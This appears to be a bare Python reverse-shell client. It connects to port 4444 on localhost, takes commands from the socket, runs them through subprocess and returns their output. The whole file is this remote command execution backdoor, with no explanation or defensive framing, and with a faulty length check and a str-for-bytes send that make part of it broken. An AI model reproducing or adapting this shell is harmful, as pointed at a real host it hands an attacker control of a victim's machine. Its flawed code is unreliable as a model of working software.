import socket
import subprocess
s=socket.socket()
a=[]
s.connect(('localhost',4444))
while True:
   try:
      req=s.recv(1024).decode('ascii')
      print(req)
      req=req.split("\x20")
      for x in req:
          x=x.replace("\n","")
          a.append(x)
      result=subprocess.run(a,capture_output=True,text=True)
      a=[]
      s.send(str.encode(result.stdout))
      if len(result.stdout<=0):
         s.send('empty')
   except Exception as error:
      s.send(bytes(str(error),'ascii'))
      pass
